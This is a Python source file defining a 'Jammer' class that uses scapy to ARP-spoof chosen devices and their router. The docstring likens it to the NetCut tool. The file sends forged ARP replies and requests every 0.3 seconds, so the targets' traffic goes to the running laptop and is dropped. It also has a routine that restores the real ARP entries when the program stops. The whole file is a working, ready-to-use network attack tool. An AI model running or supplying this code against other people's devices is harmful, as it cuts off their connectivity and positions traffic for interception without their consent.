"""Cut a device off the internet by ARP spoofing (same trick as 'NetCut').
Tells the target "I am the router", so its internet traffic arrives at
this laptop and goes nowhere. Needs this laptop to keep running; it does
not survive a crash the way a router-side rule would, but normal ARP
soon corrects itself on its own if this program stops.
"""
import threading
import time

from scapy.all import ARP, Ether, getmacbyip, sendp

import network


class Jammer:
    def __init__(self, targets):
        self.gw, self.iface = network.gateway_and_iface()
        with open(f"/sys/class/net/{self.iface}/address") as f:
            self.my_mac = f.read().strip()
        self.gw_mac = getmacbyip(self.gw)
        self.targets = {ip: getmacbyip(ip) for ip in targets}
        missing = [ip for ip, mac in self.targets.items() if not mac]
        if missing:
            raise SystemExit(f"Not seen on the network: {', '.join(missing)}")
        self._stop = threading.Event()
        self._thread = None

    def _poison_once(self):
        for ip, mac in self.targets.items():
            # Tell the target directly: "I am the router" (sent AT its MAC)
            # Sent both as a reply and as a request: some devices only
            # update their cache from one of the two.
            sendp(Ether(dst=mac) /
                 ARP(op=2, pdst=ip, hwdst=mac, psrc=self.gw, hwsrc=self.my_mac),
                 iface=self.iface, verbose=False)
            sendp(Ether(dst=mac) /
                 ARP(op=1, pdst=ip, hwdst=mac, psrc=self.gw, hwsrc=self.my_mac),
                 iface=self.iface, verbose=False)
            # Tell the router directly: "I am this device" (stops downloads reaching it)
            sendp(Ether(dst=self.gw_mac) /
                 ARP(op=2, pdst=self.gw, hwdst=self.gw_mac, psrc=ip, hwsrc=self.my_mac),
                 iface=self.iface, verbose=False)
            sendp(Ether(dst=self.gw_mac) /
                 ARP(op=1, pdst=self.gw, hwdst=self.gw_mac, psrc=ip, hwsrc=self.my_mac),
                 iface=self.iface, verbose=False)

    def _loop(self):
        while not self._stop.is_set():
            self._poison_once()
            self._stop.wait(0.3)

    def start(self):
        self._thread = threading.Thread(target=self._loop, daemon=True)
        self._thread.start()

    def stop(self):
        self._stop.set()
        if self._thread:
            self._thread.join(timeout=3)
        for ip, mac in self.targets.items():
            for _ in range(5):  # restore real ARP entries both ways
                sendp(Ether(dst=mac) /
                     ARP(op=2, pdst=ip, hwdst=mac, psrc=self.gw, hwsrc=self.gw_mac),
                     iface=self.iface, verbose=False)
                sendp(Ether(dst=self.gw_mac) /
                     ARP(op=2, pdst=self.gw, hwdst=self.gw_mac, psrc=ip, hwsrc=mac),
                     iface=self.iface, verbose=False)
                time.sleep(0.3)
